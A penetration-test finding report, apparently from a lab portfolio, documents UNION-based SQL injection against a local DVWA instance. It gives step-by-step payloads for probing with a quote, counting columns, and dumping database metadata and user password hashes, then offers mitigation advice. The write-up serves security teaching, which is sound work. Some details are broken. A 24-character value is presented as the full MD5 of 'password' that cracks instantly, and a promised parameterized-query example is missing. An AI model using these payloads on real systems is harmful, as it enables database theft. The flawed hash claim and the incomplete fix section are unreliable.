# Finding 01 — SQL Injection (SQLi)

<div align="center">

![Severity](https://img.shields.io/badge/Severity-Critical-critical?style=for-the-badge)
![OWASP](https://img.shields.io/badge/OWASP-A03%3A%20Injection-red?style=for-the-badge)
![Status](https://img.shields.io/badge/Status-Exploited-darkred?style=for-the-badge)
![Tool](https://img.shields.io/badge/Tool-Burp%20Suite%20Repeater-FF6633?style=for-the-badge)

</div>

---

## Vulnerability Summary

| Field              | Details                                                         |
| ------------------ | --------------------------------------------------------------- |
| **Vulnerability**  | SQL Injection (UNION-based)                                     |
| **Location**       | `http://localhost:8080/dvwa/vulnerabilities/sqli/`              |
| **Parameter**      | `id` (GET/POST parameter)                                       |
| **Severity**       | 🔴 Critical                                                     |
| **OWASP Category** | A03:2021 — Injection                                            |
| **CVSS Score**     | 9.8 (Critical)                                                  |
| **Impact**         | Full database extraction, authentication bypass, data tampering |

---

## 🔍 Description

SQL Injection is a code injection technique that exploits applications which construct database queries by directly concatenating user-supplied input into a SQL string — without first validating or sanitizing it.

When a web application runs a query like:

```sql
SELECT first_name, last_name FROM users WHERE user_id = '[USER INPUT]';
```

...and places raw user input directly into that string, an attacker can **break out of the intended string context** by injecting SQL syntax of their own. The database engine has no way to distinguish between the developer's intended SQL and the attacker's injected SQL — it simply executes whatever it receives.

### Why This Is Critical

SQL Injection is ranked as one of the most severe web vulnerabilities because a single exploitable input field can give an attacker complete control over the underlying database. This means:

- **All stored data can be read** — user credentials, personal information, session tokens, payment data.
- **Authentication can be bypassed** — an attacker can log in as any user, including administrators, without knowing their password.
- **Data can be modified or deleted** — records can be tampered with or destroyed entirely.
- **In some configurations, the database can be used to execute OS commands** — escalating from database compromise to full server compromise.

---

## Exploitation

### Step 1 — Confirm Injection Point

The first step is to confirm that the input field is actually injectable. Submitting a single quote (`'`) causes the application to throw a database error, because the quote breaks the syntax of the underlying SQL query:

```
Input: 1'
Error: You have an error in your SQL syntax...
```

This error message is itself a finding — it confirms injection _and_ leaks the database engine type (MySQL).

### Step 2 — Determine Column Count

Before a UNION attack can extract data, we need to know how many columns the original query returns. The `ORDER BY` technique is used — incrementing the column number until the query breaks:

```sql
1' ORDER BY 1 --    ✔ No error
1' ORDER BY 2 --    ✔ No error
1' ORDER BY 3 --    ✖ Error — query has 2 columns
```

The original query returns **2 columns**.

### Step 3 — Extract Database Metadata

With the column count confirmed, a `UNION SELECT` payload is used to retrieve information about the database environment itself:

```sql
' UNION SELECT user(), database() --
```

**Result:**

```
user()      → dvwa@localhost
database()  → dvwa
```

This tells us the database username (`dvwa`) and the active database name (`dvwa`), which is the starting point for enumerating tables.

### Step 4 — Extract User Credentials

With the database structure mapped, the final payload extracts the full contents of the `users` table — including usernames and MD5-hashed passwords:

```sql
' UNION SELECT user, password FROM users --
```

**Extracted data:**

```
admin    →  5f4dcc3b5aa765d61d8327de  (MD5 of "password")
gordonb  →  e99a18c428cb38d5f260853678922e03
1337     →  8d3533d75ae2c3966d7e0d4fcc69216b
pablo    →  0d107d09f5bbe40cade3de5c71e9e9b7
smithy   →  5f4dcc3b5aa765d61d8327de
```

These MD5 hashes can be cracked offline using tools like **hashcat** or looked up in public rainbow tables — `5f4dcc3b5aa765d61d8327de` decodes instantly to `password`.

---

## 📸 Proof of Exploitation

![SQL Injection - Credential Extraction](sql_injection.jpeg)

_Burp Suite Repeater showing the UNION-based payload (left) and the extracted user credentials from the database (right)._

---

## 🛡️ Mitigation

**Primary Fix — Use Parameterized Queries (Prepared Statements)**

The root cause of SQL Injection is string concatenation. The correct fix is to never place user input directly into a SQL string. Instead, use parameterized queries, where the SQL structure is defined first and user data is passed separately:

**Additional Hardening Measures**

- Apply the **principle of least privilege** to database accounts — the web application's DB user should only have `SELECT` access on the tables it needs, never `DROP`, `INSERT`, or admin privileges.
- **Disable detailed database error messages** in production. Error messages that reveal table names, query structure, or database engine version (as seen in Step 1) give attackers a significant head start.
- Deploy a **Web Application Firewall (WAF)** as a secondary defense layer to detect and block common SQLi patterns — but never as the _only_ defense.
- Conduct regular **code reviews** and use static analysis tools to detect unsafe query construction before code reaches production.

---

<div align="center">

_← [Back to Vulnerability Index](../README.md) &nbsp;|&nbsp; Next Finding: [02 — XSS →](../02-xss/finding.md)_

</div>
